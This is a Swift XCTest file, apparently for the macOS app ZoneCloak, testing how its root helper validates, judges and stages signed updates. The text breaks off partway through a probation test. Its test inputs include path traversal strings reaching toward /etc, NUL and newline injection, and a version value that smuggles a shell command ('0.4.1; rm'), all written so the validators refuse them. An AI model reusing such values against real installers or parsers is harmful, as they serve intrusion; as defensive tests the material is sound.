import XCTest
@testable import ZCCore

/// The root helper's part of an update (0.4.0): the request and its answer, the judge, the marker
/// with probation, the result file, and `admin thaw`.
final class HelperUpdateTests: XCTestCase {
    private let home = "/Users/sample"
    private let folder = "/Users/sample/Library/Application Support/ZoneCloak/updates"
    private let zipName = "ZoneCloak-0.4.1-macos15.zip"
    private let digest = String(repeating: "c4", count: 32)
    private let cdhash = String(repeating: "0a", count: 20)
    private let t0: Timestamp = 1_800_000_000
    private let catalog = ZoneCatalog(names: ["Asia/Tokyo"])

    private func version(_ text: String) -> ReleaseVersion { ReleaseVersion(text)! }

    // MARK: The request

    func testASubmissionNamesTwoFilesOfAFixedFormInTheOwnersUpdatesFolder() throws {
        let submission = try XCTUnwrap(UpdateSubmission(userHome: home, zipName: zipName))
        XCTAssertEqual(submission.zipPath, folder + "/" + zipName)
        XCTAssertEqual(submission.bundlePath, folder + "/" + zipName + ".sigstore.json")
        XCTAssertTrue(submission.isWellFormed(userHome: home))
        XCTAssertFalse(submission.isWellFormed(userHome: "/Users/other"), "another user's folder is not the owner's")
        XCTAssertNil(UpdateSubmission(userHome: home, zipName: "payload.zip"))
        XCTAssertNil(UpdateSubmission(userHome: home, zipName: "../" + zipName))
        XCTAssertNil(UpdateSubmission(userHome: "Users/sample", zipName: zipName))
        XCTAssertNil(UpdateSubmission(userHome: "/", zipName: zipName))
        XCTAssertNil(UpdateSubmission(userHome: "/Users/../sample", zipName: zipName))
    }

    func testAnyOtherPathIsRefusedByItsText() {
        let zip = folder + "/" + zipName
        let bundle = zip + ".sigstore.json"
        let bad: [(String, String, String)] = [
            ("another folder", "/tmp/" + zipName, "/tmp/" + zipName + ".sigstore.json"),
            ("the bundle elsewhere", zip, "/tmp/" + zipName + ".sigstore.json"),
            ("the archive elsewhere", "/tmp/" + zipName, bundle),
            ("a folder below", folder + "/x/" + zipName, folder + "/x/" + zipName + ".sigstore.json"),
            ("dot dot", folder + "/../updates/" + zipName, bundle),
            ("dot dot into another place", folder + "/../../../../../../etc/" + zipName, bundle),
            ("a doubled slash", folder + "//" + zipName, folder + "//" + zipName + ".sigstore.json"),
            ("a dot part", folder + "/./" + zipName, bundle),
            ("a folder that only starts alike", folder + "-evil/" + zipName, folder + "-evil/" + zipName + ".sigstore.json"),
            ("a relative path", "Library/Application Support/ZoneCloak/updates/" + zipName, bundle),
            ("the home written with a tilde", "~/Library/Application Support/ZoneCloak/updates/" + zipName, bundle),
            ("an archive of another name", folder + "/payload.zip", folder + "/payload.zip.sigstore.json"),
            ("a bundle of another archive", zip, folder + "/ZoneCloak-0.4.2-macos15.zip.sigstore.json"),
            ("a bundle of another ending", zip, zip + ".json"),
            ("the same file twice", zip, zip),
            ("swapped", bundle, zip),
            ("a trailing slash", zip + "/", bundle),
            ("a newline", zip + "\n", bundle),
            ("a NUL", folder + "/ZoneCloak-0.4.1-macos15.zip\u{0}", bundle),
            ("empty", "", ""),
            ("upper case of the folder", folder.uppercased() + "/" + zipName, bundle),
        ]
        for (what, zipPath, bundlePath) in bad {
            let submission = UpdateSubmission(zipPath: zipPath, bundlePath: bundlePath)
            XCTAssertFalse(submission.isWellFormed(userHome: home), what)
            XCTAssertThrowsError(try HelperRequest.installUpdate(submission).validate(catalog: catalog, userHome: home), what)
        }
        // Too long to be a path at all.
        let long = "/Users/" + String(repeating: "a", count: 600)
        XCTAssertNil(UpdateSubmission(userHome: long, zipName: zipName))
    }

    func testTheRequestNeedsNoAdministratorAndCrossesTheChannelAsItIs() throws {
        let submission = try XCTUnwrap(UpdateSubmission(userHome: home, zipName: zipName))
        let request = HelperRequest.installUpdate(submission)
        XCTAssertFalse(request.needsAdmin)
        let data = try HelperChannel.encode(request)
        XCTAssertEqual(try HelperChannel.decodeRequest(data, catalog: catalog, userHome: home), request)
        let object = try XCTUnwrap(JSONSerialization.jsonObject(with: data) as? [String: Any])
        XCTAssertEqual(object["request"] as? String, "installUpdate")
        XCTAssertEqual(Set(object.keys), ["request", "update"])
        XCTAssertEqual(Set((object["update"] as? [String: Any] ?? [:]).keys), ["zip", "bundle"])
        // The same bytes for another owner are refused: the folder is worked out from the owner served.
        XCTAssertThrowsError(try HelperChannel.decodeRequest(data, catalog: catalog, userHome: "/Users/other")) {
            XCTAssertEqual($0 as? HelperMessageError, .path)
        }
        XCTAssertEqual(HelperMessageError.path.reply, .refused)
    }

    func testARequestOfAnyOtherShapeIsMalformed() {
        let zip = folder + "/" + zipName
        for text in [
            #"{"request":"installUpdate"}"#,
            #"{"request":"installUpdate","update":{"zip":"\#(zip)"}}"#,
            #"{"request":"installUpdate","update":{"zip":"\#(zip)","bundle":"\#(zip).sigstore.json","version":"9.9.9"}}"#,
            #"{"request":"installUpdate","update":{"zip":"\#(zip)","bundle":"\#(zip).sigstore.json"},"authorization":"AAAA"}"#,
            #"{"request":"installUpdate","update":{"zip":1,"bundle":2}}"#,
            #"{"request":"installUpdate","update":["\#(zip)","\#(zip).sigstore.json"]}"#,
        ] {
            XCTAssertThrowsError(try HelperChannel.decodeRequest(Data(text.utf8), catalog: catalog, userHome: home), text) {
                XCTAssertEqual($0 as? HelperMessageError, .malformed)
            }
        }
    }

    func testNeitherTheRequestNorTheSubmissionPrintsAPath() throws {
        let submission = try XCTUnwrap(UpdateSubmission(userHome: home, zipName: zipName))
        for text in ["\(submission)", "\(HelperRequest.installUpdate(submission))", String(reflecting: submission),
                     String(reflecting: HelperRequest.installUpdate(submission))] {
            XCTAssertFalse(text.contains("sample"), text)
            XCTAssertFalse(text.contains("0.4.1"), text)
            XCTAssertFalse(text.contains("/"), text)
        }
        XCTAssertEqual(AgentHelperLink.timeout(for: .installUpdate(submission)), 180)
    }

    // MARK: The answer

    func testTheAnswerSaysTheVersionOrTheClassAndKindOfTheRefusal() throws {
        var replies: [UpdateReply] = [.accepted(version: version("0.4.1"))]
        replies += UpdateRefusal.allCases.map { .refused($0) }
        for reply in replies {
            let data = try HelperChannel.encode(HelperReply.update(reply))
            XCTAssertEqual(try HelperChannel.decodeReply(data), .update(reply))
        }
        let accepted = try XCTUnwrap(String(data: HelperChannel.encode(HelperReply.update(.accepted(version: version("0.4.1")))), encoding: .utf8))
        XCTAssertEqual(accepted, #"{"reply":"update","update":{"outcome":"accepted","version":"0.4.1"}}"#)
        let refused = try XCTUnwrap(String(data: HelperChannel.encode(HelperReply.update(.refused(.notNewer))), encoding: .utf8))
        XCTAssertEqual(refused, #"{"reply":"update","update":{"class":"notApplicable","kind":"notNewer","outcome":"refused"}}"#)
    }

    func testAnAnswerOfAnyOtherShapeIsNotRead() {
        for text in [
            #"{"reply":"update"}"#,
            #"{"reply":"update","update":{"outcome":"accepted"}}"#,
            #"{"reply":"update","update":{"outcome":"accepted","version":"0.4.1-dev"}}"#,
            #"{"reply":"update","update":{"outcome":"accepted","version":"0.4.1; rm"}}"#,
            #"{"reply":"update","update":{"outcome":"accepted","version":"0.4.1","kind":"x"}}"#,
            #"{"reply":"update","update":{"outcome":"refused","class":"local","kind":"provenance"}}"#,
            #"{"reply":"update","update":{"outcome":"refused","class":"provenance","kind":"busy"}}"#,
            #"{"reply":"update","update":{"outcome":"refused","class":"local","kind":"somethingNew"}}"#,
            #"{"reply":"update","update":{"outcome":"refused","kind":"busy"}}"#,
            #"{"reply":"update","update":{"outcome":"installed"}}"#,
            #"{"reply":"update","update":{"outcome":"refused","class":"local","kind":"busy"},"status":{}}"#,
        ] {
            XCTAssertThrowsError(try HelperChannel.decodeReply(Data(text.utf8)), text)
        }
    }

    func testEveryRefusalHasItsClass() {
        let provenance: Set<UpdateRefusal> = [.provenance, .subjectMismatch]
        let notApplicable: Set<UpdateRefusal> = [.notRelease, .notNewer, .systemTooOld]
        for refusal in UpdateRefusal.allCases {
            let expected: UpdateRefusalClass = provenance.contains(refusal) ? .provenance : (notApplicable.contains(refusal) ? .notApplicable : .local)
            XCTAssertEqual(refusal.refusalClass, expected, refusal.rawValue)
        }
        XCTAssertEqual("\(UpdateDecision.refuse(.notNewer))", "update refused (notApplicable: notNewer)")
        XCTAssertEqual("\(UpdateDecision.accept(version: version("0.4.1"), zipSHA256: digest))", "update 0.4.1 accepted")
        XCTAssertFalse("\(UpdateDecision.accept(version: version("0.4.1"), zipSHA256: digest))".contains(digest))
    }

    // MARK: Staging

    func testOnlyTwoRegularFilesWithinTheirLimitsAreStaged() {
        func shape(_ bytes: Int, regular: Bool = true) -> UpdateFileShape { UpdateFileShape(isRegularFile: regular, bytes: bytes) }
        XCTAssertNil(HelperUpdate.stagingFailure(zip: shape(1), bundle: shape(1)))
        XCTAssertNil(HelperUpdate.stagingFailure(zip: shape(UpdateLimits.zipBytes), bundle: shape(UpdateLimits.bundleBytes)))
        XCTAssertEqual(HelperUpdate.stagingFailure(zip: nil, bundle: shape(1)), .unreadable)
        XCTAssertEqual(HelperUpdate.stagingFailure(zip: shape(1), bundle: nil), .unreadable)
        XCTAssertEqual(HelperUpdate.stagingFailure(zip: shape(1, regular: false), bundle: shape(1)), .notRegularFile)
        XCTAssertEqual(HelperUpdate.stagingFailure(zip: shape(1), bundle: shape(1, regular: false)), .notRegularFile)
        XCTAssertEqual(HelperUpdate.stagingFailure(zip: shape(0), bundle: shape(1)), .size)
        XCTAssertEqual(HelperUpdate.stagingFailure(zip: shape(1), bundle: shape(0)), .size)
        XCTAssertEqual(HelperUpdate.stagingFailure(zip: shape(UpdateLimits.zipBytes + 1), bundle: shape(1)), .size)
        XCTAssertEqual(HelperUpdate.stagingFailure(zip: shape(1), bundle: shape(UpdateLimits.bundleBytes + 1)), .size)
        XCTAssertEqual(HelperUpdate.stagingFailure(zip: shape(-1), bundle: shape(1)), .size)
        for failure in UpdateStagingFailure.allCases { XCTAssertEqual(failure.refusal.refusalClass, .local) }
    }

    func testRootUnpacksOnlyWhatIsStagedAndProven() {
        XCTAssertTrue(HelperUpdate.mayUnpack(staging: .staged(zipSHA256: digest), provenance: .proven(subjectName: zipName)))
        XCTAssertFalse(HelperUpdate.mayUnpack(staging: .staged(zipSHA256: digest), provenance: .refused))
        XCTAssertFalse(HelperUpdate.mayUnpack(staging: .staged(zipSHA256: digest), provenance: nil))
        XCTAssertFalse(HelperUpdate.mayUnpack(staging: .failed(.copy), provenance: .proven(subjectName: zipName)))
    }

    // MARK: The judge

    private var goodBundle: UpdateBundleFacts {
        let signing = CodeSigningFacts(cdhash: cdhash, flags: ["adhoc", "runtime"])
        return UpdateBundleFacts(appIsBundle: true, executableIsFile: true, helperIsFile: true, scriptIsFile: true, appVerified: true,
                                 helperVerified: true, bundleIdentifier: "app.zonecloak.ZoneCloak", version: "0.4.1", minimumSystem: "15.0",
                                 appSigning: signing, helperSigning: signing, appSigningIdentifier: "app.zonecloak.ZoneCloak",
                                 helperSigningIdentifier: "dev.lumen.helper",
                                 appEntitlements: ["com.apple.security.automation.apple-events"], helperEntitlements: [])
    }

    private var goodFacts: UpdateJudgeFacts {
        UpdateJudgeFacts(updateInFlight: false, staging: .staged(zipSHA256: digest), provenance: .proven(subjectName: zipName),
                         bundle: goodBundle, installedVersion: "0.4.0", systemVersion: "15.6.1")
    }

    func testAProvenNewerReleaseThatPassesEveryCheckIsAccepted() {
        XCTAssertEqual(HelperUpdate.judge(goodFacts), .accept(version: version("0.4.1"), zipSHA256: digest))
        // A development build is updated to the release of its own numbers.
        var facts = goodFacts
        facts.installedVersion = "0.4.1-dev"
        XCTAssertEqual(HelperUpdate.judge(facts), .accept(version: version("0.4.1"), zipSHA256: digest))
        // A build with fewer entitlements than the list allows is taken; the attestation may give a path.
        facts = goodFacts
        facts.bundle?.appEntitlements = []
        facts.provenance = .proven(subjectName: "dist/release/" + zipName)
        XCTAssertEqual(HelperUpdate.judge(facts), .accept(version: version("0.4.1"), zipSHA256: digest))
    }

    func testEachFactWrongInTurnRefuses() {
        typealias Change = (inout UpdateJudgeFacts) -> Void
        let noRuntime = CodeSigningFacts(cdhash: cdhash, flags: ["adhoc"])
        let noHash = CodeSigningFacts(cdhash: nil, flags: ["adhoc", "runtime"])
        let table: [(String, UpdateRefusal, Change)] = [
            ("another update under way", .busy, { $0.updateInFlight = true }),
            ("a file that could not be opened", .unreadable, { $0.staging = .failed(.unreadable) }),
            ("not a regular file", .notRegularFile, { $0.staging = .failed(.notRegularFile) }),
            ("beyond the size", .size, { $0.staging = .failed(.size) }),
            ("the copy failed", .stage, { $0.staging = .failed(.copy) }),
            ("a digest that is none", .stage, { $0.staging = .staged(zipSHA256: "abc") }),
            ("the verifier refused", .provenance, { $0.provenance = .refused }),
            ("the verifier was not asked", .provenance, { $0.provenance = nil }),
            ("not unpacked", .unpack, { $0.bundle = nil }),
            ("no app", .incomplete, { $0.bundle?.appIsBundle = false }),
            ("no program", .incomplete, { $0.bundle?.executableIsFile = false }),
            ("no helper inside", .incomplete, { $0.bundle?.helperIsFile = false }),
            ("no update script", .incomplete, { $0.bundle?.scriptIsFile = false }),
            ("the app's signature does not verify", .signature, { $0.bundle?.appVerified = false }),
            ("the helper's signature does not verify", .signature, { $0.bundle?.helperVerified = false }),
            ("another bundle identifier", .identifier, { $0.bundle?.bundleIdentifier = "com.example.other" }),
            ("no bundle identifier", .identifier, { $0.bundle?.bundleIdentifier = nil }),
            ("the signature states another identifier", .identifier, { $0.bundle?.appSigningIdentifier = "zonecloak" }),
            ("the helper inside is another program", .identifier, { $0.bundle?.helperSigningIdentifier = "com.example.helper" }),
            ("the helper's identifier unread", .identifier, { $0.bundle?.helperSigningIdentifier = nil }),
            ("the app is not hardened", .notHardened, { $0.bundle?.appSigning = noRuntime }),
            ("the helper is not hardened", .notHardened, { $0.bundle?.helperSigning = noRuntime }),
            ("the app's signature unread", .notHardened, { $0.bundle?.appSigning = nil }),
            ("the helper's code hash unread", .notHardened, { $0.bundle?.helperSigning = noHash }),
            ("an entitlement not on the list", .entitlements,
             { $0.bundle?.appEntitlements = ["com.apple.security.automation.apple-events", "com.apple.security.cs.disable-library-validation"] }),
            ("an entitlement nobody has heard of", .entitlements, { $0.bundle?.appEntitlements = ["com.example.new"] }),
            ("the app's entitlements unread", .entitlements, { $0.bundle?.appEntitlements = nil }),
            ("the helper carries an entitlement", .entitlements, { $0.bundle?.helperEntitlements = ["com.apple.security.automation.apple-events"] }),
            ("the helper's entitlements unread", .entitlements, { $0.bundle?.helperEntitlements = nil }),
            ("no version", .versionUnreadable, { $0.bundle?.version = nil }),
            ("a version not of the form", .versionUnreadable, { $0.bundle?.version = "0.4.1 (beta)" }),
            ("no minimum system", .versionUnreadable, { $0.bundle?.minimumSystem = nil }),
            ("the attestation is about another version", .subjectMismatch, { $0.provenance = .proven(subjectName: "ZoneCloak-0.4.2-macos15.zip") }),
            ("the attestation is about another file", .subjectMismatch, { $0.provenance = .proven(subjectName: "install.sh") }),
            ("not a release", .notRelease, {
                $0.bundle?.version = "0.4.1-dev"
                $0.provenance = .proven(subjectName: "ZoneCloak-0.4.1-dev-macos15.zip")
            }),
            ("the installed version unknown", .installedUnknown, { $0.installedVersion = nil }),
            ("the installed version unreadable", .installedUnknown, { $0.installedVersion = "latest" }),
            ("the system unknown", .installedUnknown, { $0.systemVersion = nil }),
            ("the same version", .notNewer, { $0.installedVersion = "0.4.1" }),
            ("a downgrade", .notNewer, { $0.installedVersion = "0.5.0" }),
            ("a downgrade from a development build of a later version", .notNewer, { $0.installedVersion = "0.4.2-dev" }),
            ("a newer system needed", .systemTooOld, { $0.bundle?.minimumSystem = "26.0" }),
        ]
        var seen: Set<UpdateRefusal> = []
        for (what, refusal, change) in table {
            var facts = goodFacts
            change(&facts)
            XCTAssertEqual(HelperUpdate.judge(facts), .refuse(refusal), what)
            seen.insert(refusal)
        }
        // Every refusal the judge can give is in the table; `notStarted` is the macOS layer's own.
        XCTAssertEqual(seen, Set(UpdateRefusal.allCases).subtracting([.notStarted]))
    }

    func testNothingAnUnprovenArchiveSaysAboutItselfIsLookedAt() {
        // Everything about the bundle is wrong, and it claims to be older: the answer is still
        // "not what was published", the one class that offers the user nothing.
        var facts = goodFacts
        facts.provenance = .refused
        facts.bundle?.appVerified = false
        facts.bundle?.version = "0.0.1"
        facts.installedVersion = nil
        XCTAssertEqual(HelperUpdate.judge(facts), .refuse(.provenance))
        // And a busy helper says so before it says anything about the files.
        facts.updateInFlight = true
        XCTAssertEqual(HelperUpdate.judge(facts), .refuse(.busy))
    }

    func testTheEntitlementsAllowedAreExactlyThoseThePackagingGives() throws {
        let root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
        let data = try Data(contentsOf: root.appendingPathComponent("packaging/ZoneCloak.entitlements"))
        let plist = try XCTUnwrap(PropertyListSerialization.propertyList(from: data, options: [], format: nil) as? [String: Any])
        XCTAssertEqual(Set(plist.keys), Set(HelperUpdate.allowedAppEntitlements))
        XCTAssertEqual(HelperUpdate.allowedHelperEntitlements, [])
        // None of the entitlements the installer refuses is on the list.
        XCTAssertTrue(Set(HelperUpdate.allowedAppEntitlements).isDisjoint(with: CodesignParse.forbiddenEntitlements))
        // The identifiers the judge holds a bundle to are the ones the packaging writes.
        let info = try String(contentsOf: root.appendingPathComponent("packaging/Info.plist.in"), encoding: .utf8)
        XCTAssertTrue(info.contains("<string>\(HelperUpdate.appIdentifier)</string>"))
        XCTAssertEqual(HelperUpdate.installedInfo, "/Applications/ZoneCloak.app/Contents/Info.plist")
    }

    // MARK: Reading a bundle

    private func plist(_ entries: [String: Any]) -> Data {
        // swiftlint:disable:next force_try
        try! PropertyListSerialization.data(fromPropertyList: entries, format: .xml, options: 0)
    }

    func testAnInfoPlistGivesTheThreeValuesAsPlainShortText() {
        let info = HelperUpdate.info(plist(["CFBundleIdentifier": "app.zonecloak.ZoneCloak", "ZCVersion": "0.4.1", "LSMinimumSystemVersion": "15.0",
                                            "ZCRepository": "o/n"]))
        XCTAssertEqual(info.identifier, "app.zonecloak.ZoneCloak")
        XCTAssertEqual(info.version, "0.4.1")
        XCTAssertEqual(info.minimumSystem, "15.0")
        let odd = HelperUpdate.info(plist(["CFBundleIdentifier": 7, "ZCVersion": "0.4.1\n", "LSMinimumSystemVersion": String(repeating: "1", count: 300)]))
        XCTAssertNil(odd.identifier)
        XCTAssertNil(odd.version)
        XCTAssertNil(odd.minimumSystem)
        XCTAssertNil(HelperUpdate.info(nil).version)
        XCTAssertNil(HelperUpdate.info(Data("not a plist".utf8)).version)
        XCTAssertNil(HelperUpdate.info(plist(["ZCVersion": "0.4.1"]) + Data(count: BundleInfo.maxInfoBytes)).version)
    }

    func testTheInstalledVersionIsBelievedOnlyFromRootsOwnFile() {
        let data = plist(["ZCVersion": "0.4.0"])
        let rootFolders: [(ownerUID: UInt32, mode: UInt32, isFolder: Bool)] = [(0, 0o755, true), (0, 0o755, true)]
        XCTAssertEqual(HelperUpdate.installedVersion(info: data, ownerUID: 0, mode: 0o644, isRegularFile: true, linkCount: 1, folders: rootFolders), "0.4.0")
        XCTAssertNil(HelperUpdate.installedVersion(info: data, ownerUID: 501, mode: 0o644, isRegularFile: true, linkCount: 1, folders: rootFolders))
        XCTAssertNil(HelperUpdate.installedVersion(info: data, ownerUID: 0, mode: 0o664, isRegularFile: true, linkCount: 1, folders: rootFolders))
        XCTAssertNil(HelperUpdate.installedVersion(info: data, ownerUID: 0, mode: 0o646, isRegularFile: true, linkCount: 1, folders: rootFolders))
        XCTAssertNil(HelperUpdate.installedVersion(info: data, ownerUID: 0, mode: 0o644, isRegularFile: false, linkCount: 1, folders: rootFolders))
        XCTAssertNil(HelperUpdate.installedVersion(info: nil, ownerUID: 0, mode: 0o644, isRegularFile: true, linkCount: 1, folders: rootFolders))
        // A second name of the file (a hard link kept from an older version) does not stand for the installation.
        XCTAssertNil(HelperUpdate.installedVersion(info: data, ownerUID: 0, mode: 0o644, isRegularFile: true, linkCount: 2, folders: rootFolders))
        // Nor does a folder of the owner's, a writable one, a link in place of a folder, or a missing one.
        XCTAssertNil(HelperUpdate.installedVersion(info: data, ownerUID: 0, mode: 0o644, isRegularFile: true, linkCount: 1,
                                                   folders: [(501, 0o755, true), (0, 0o755, true)]))
        XCTAssertNil(HelperUpdate.installedVersion(info: data, ownerUID: 0, mode: 0o644, isRegularFile: true, linkCount: 1,
                                                   folders: [(0, 0o775, true), (0, 0o755, true)]))
        XCTAssertNil(HelperUpdate.installedVersion(info: data, ownerUID: 0, mode: 0o644, isRegularFile: true, linkCount: 1,
                                                   folders: [(0, 0o755, true), (0, 0o755, false)]))
        XCTAssertNil(HelperUpdate.installedVersion(info: data, ownerUID: 0, mode: 0o644, isRegularFile: true, linkCount: 1,
                                                   folders: [(0, 0o755, true)]))
    }

    func testEntitlementKeysAndTheSigningIdentifierAreRead() {
        let xml = """
            Executable=/private/var/stage/ZoneCloak.app/Contents/MacOS/zonecloak
            <?xml version="1.0" encoding="UTF-8"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
            <plist version="1.0"><dict><key>com.apple.security.automation.apple-events</key><true/><key>com.example.off</key><false/></dict></plist>
            """
        XCTAssertEqual(CodesignParse.entitlementKeys(Data(xml.utf8)), ["com.apple.security.automation.apple-events", "com.example.off"],
                       "a key set to false is still a key")
        XCTAssertEqual(CodesignParse.entitlementKeys(Data("Executable=/x/y\n".utf8)), [])
        XCTAssertEqual(CodesignParse.entitlementKeys(Data()), [])
        XCTAssertNil(CodesignParse.entitlementKeys(Data("Executable=/x/y\ncodesign: something went wrong\n".utf8)))
        XCTAssertNil(CodesignParse.entitlementKeys(Data("<plist version=\"1.0\"><array/></plist>".utf8)))
        XCTAssertNil(CodesignParse.entitlementKeys(Data("<plist version=\"1.0\"><dict><key>a".utf8)))
        XCTAssertNil(CodesignParse.entitlementKeys(Data([0xFF, 0xFE, 0x00])))

        let dvvv = "Executable=/x\nIdentifier=dev.lumen.helper\nFormat=Mach-O thin (arm64)\nCodeDirectory v=20500 size=1 flags=0x10002(adhoc,runtime) hashes=1\n"
        XCTAssertEqual(CodesignParse.identifier(dvvv), "dev.lumen.helper")
        XCTAssertNil(CodesignParse.identifier("Format=Mach-O\n"))
        XCTAssertNil(CodesignParse.identifier("Identifier=../../x\n"))
        XCTAssertNil(CodesignParse.identifier("Identifier=zonecloak-5555494423\n"), "an ad-hoc name without a dot is no identifier of ours")
    }

    // MARK: The marker

    func testTheMarkerIsWrittenForAnAcceptedUpdateAndReadBack() throws {
        let accepted = UpdateDecision.accept(version: version("0.4.1"), zipSHA256: digest)
        let marker = try XCTUnwrap(HelperUpdate.marker(for: accepted, now: t0))
        XCTAssertEqual(marker.version, version("0.4.1"))
        XCTAssertEqual(marker.zipSHA256, digest)
        XCTAssertEqual(marker.startedAt, t0)
        XCTAssertEqual(marker.recordSchema, HelperRecord.currentSchema)
        XCTAssertLessThanOrEqual(marker.encoded().count, UpdateLimits.markerBytes)
        XCTAssertEqual(UpdateMarker.parse(marker.encoded()), marker)
        XCTAssertNil(HelperUpdate.marker(for: .refuse(.notNewer), now: t0))
        XCTAssertFalse("\(marker)".contains(digest))
    }

    func testAMarkerOfAnyOtherFormIsNoMarker() {
        func marker(_ change: (inout [String: Any]) -> Void) -> Data {
            var object: [String: Any] = ["schema": 1, "version": "0.4.1", "sha256": digest, "startedAt": t0, "recordSchema": 2]
            change(&object)
            // swiftlint:disable:next force_try
            return try! JSONSerialization.data(withJSONObject: object)
        }
        XCTAssertNotNil(UpdateMarker.parse(marker { _ in }))
        XCTAssertNil(UpdateMarker.parse(Data()))
        XCTAssertNil(UpdateMarker.parse(Data("marker".utf8)))
        XCTAssertNil(UpdateMarker.parse(marker { $0["schema"] = 2 }))
        XCTAssertNil(UpdateMarker.parse(marker { $0["version"] = "0.4.1-dev" }), "only a release is ever installed")
        XCTAssertNil(UpdateMarker.parse(marker { $0["version"] = "new" }))
        XCTAssertNil(UpdateMarker.parse(marker { $0["sha256"] = "abc" }))
        XCTAssertNil(UpdateMarker.parse(marker { $0["startedAt"] = -1 }))
        XCTAssertNil(UpdateMarker.parse(marker { $0["startedAt"] = "now" }))
        XCTAssertNil(UpdateMarker.parse(marker { $0["recordSchema"] = 0 }))
        XCTAssertNil(UpdateMarker.parse(marker { $0.removeValue(forKey: "recordSchema") }))
        XCTAssertNil(UpdateMarker.parse(marker { $0["padding"] = String(repeating: "x", count: UpdateLimits.markerBytes) }))
    }

    func testAMarkerIsFreshForFiveMinutesAndNoLonger() throws {
        let marker = try XCTUnwrap(UpdateMarker(version: version("0.4.1"), zipSHA256: digest, startedAt: t0))
        XCTAssertEqual(HelperUpdate.markerLife, 300)
        // (now, fresh)
        let table: [(Timestamp, Bool)] = [(t0, true), (t0 + 1, true), (t0 + 300, true), (t0 + 300.5, false), (t0 + 3600, false),
                                          (t0 - 1, false), (.infinity, false), (.nan, false)]
        for (now, fresh) in table {
            XCTAssertEqual(HelperUpdate.isFresh(marker, now: now), fresh, "\(now - t0)")
            // The helper that is stopped for the swap does not let the apps go on; otherwise it does, as ever.
            XCTAssertEqual(HelperUpdate.thawsOnStop(marker: marker, now: now), !fresh, "\(now - t0)")
            // The helper that starts under it is on probation exactly as long.
            XCTAssertEqual(HelperUpdate.onProbation(startedUnder: marker, now: now), fresh, "\(now - t0)")
        }
        XCTAssertFalse(HelperUpdate.isFresh(nil, now: t0))
        XCTAssertTrue(HelperUpdate.thawsOnStop(marker: nil, now: t0))
        XCTAssertFalse(HelperUpdate.onProbation(startedUnder: nil, now: t0))
    }

    func testWhatTheHelperDoesAboutTheMarkerFile() throws {
        let marker = try XCTUnwrap(UpdateMarker(version: version("0.4.1"), zipSHA256: digest, startedAt: t0))
        let result = try XCTUnwrap(UpdateResult(version: version("0.4.1"), zipSHA256: digest, outcome: .rolledBack(.helperNotStarted), at: t0 + 20))
        let other = try XCTUnwrap(UpdateResult(version: version("0.4.0"), zipSHA256: String(repeating: "0", count: 64), outcome: .installed, at: t0 - 9000))
        XCTAssertEqual(HelperUpdate.settle(present: false, marker: nil, result: nil, now: t0), .nothing)
        // A marker nobody can read stands for nothing.
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: nil, result: nil, now: t0), .clear(writing: nil))
        // Under way: left alone, whatever result lies there.
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: marker, result: nil, now: t0 + 10), .wait)
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: marker, result: other, now: t0 + 300), .wait)
        // Stale, and the job left its word on this very update: the word stands.
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: marker, result: result, now: t0 + 301), .clear(writing: nil))
        // Stale without a word (the job died), or with the word of an earlier update: reported as failed.
        let failed = UpdateResult(version: version("0.4.1"), zipSHA256: digest, outcome: .failed(.timedOut), at: t0 + 301)
        XCTAssertNotNil(failed)
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: marker, result: nil, now: t0 + 301), .clear(writing: failed))
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: marker, result: other, now: t0 + 301), .clear(writing: failed))
    }

    func testAStaleMarkerStaysWhileLaunchdStillRunsTheJobButNotPastTheHardLimit() throws {
        let marker = try XCTUnwrap(UpdateMarker(version: version("0.4.1"), zipSHA256: digest, startedAt: t0))
        // A slow swap still reads from the stage: its marker (and so the stage) stays.
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: marker, result: nil, now: t0 + 900, jobRunning: true), .wait)
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: marker, result: nil, now: t0 + HelperUpdate.markerHardLife, jobRunning: true), .wait)
        // A job that runs past the hard limit is hung: the marker goes, reported as timed out.
        let late = t0 + HelperUpdate.markerHardLife + 1
        let failed = UpdateResult(version: version("0.4.1"), zipSHA256: digest, outcome: .failed(.timedOut), at: late)
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: marker, result: nil, now: late, jobRunning: true), .clear(writing: failed))
        // The job's own word still ends it at once.
        let result = try XCTUnwrap(UpdateResult(version: version("0.4.1"), zipSHA256: digest, outcome: .installed, at: t0 + 800))
        XCTAssertEqual(HelperUpdate.settle(present: true, marker: marker, result: result, now: t0 + 900, jobRunning: true), .clear(writing: nil))
        // A marker dated in the future is not believed on launchd's word.
        let ahead = try XCTUnwrap(UpdateMarker(version: version("0.4.1"), zipSHA256: digest, startedAt: t0 + 5000))
        if case .wait = HelperUpdate.settle(present: true, marker: ahead, result: nil, now: t0, jobRunning: true) { XCTFail("a future marker must not stand") }
    }

    func testARollbackRestoresTheSavedRecordOnlyOverANewerSchema() throws {
        let marker = try XCTUnwrap(UpdateMarker(version: version("0.4.1"), zipSHA256: digest, startedAt: t0, recordSchema: 2))
        XCTAssertTrue(HelperUpdate.rollbackRestoresRecord(marker: marker, recordSchemaNow: 3))
        XCTAssertFalse(HelperUpdate.rollbackRestoresRecord(marker: marker, recordSchemaNow: 2))
        XCTAssertFalse(HelperUpdate.rollbackRestoresRecord(marker: marker, recordSchemaNow: 1))
        XCTAssertFalse(HelperUpdate.rollbackRestoresRecord(marker: marker, recordSchemaNow: nil))
    }

    // MARK: Probation

    func testOnProbationWhatIsFrozenStaysFrozenAndNoClearPeriodRuns() {
        let fresh = LockState.fresh(at: t0)
        let thawed = LockState(frozen: false, since: t0 + 9)
        let clearing = LockState(frozen: true, since: t0, clearSince: t0 + 2)
        let held = LockState(frozen: true, reasons: [.exitUnconfirmed], since: t0)
        // A thaw is not taken.
        XCTAssertEqual(HelperUpdate.probationLock(decided: thawed, previous: fresh, enabled: true), LockState(frozen: true, since: t0))
        // The clear period does not run: the whole delay begins once probation is over.
        XCTAssertEqual(HelperUpdate.probationLock(decided: clearing, previous: fresh, enabled: true), LockState(frozen: true, since: t0))
        // A freeze with its reasons is taken as decided.
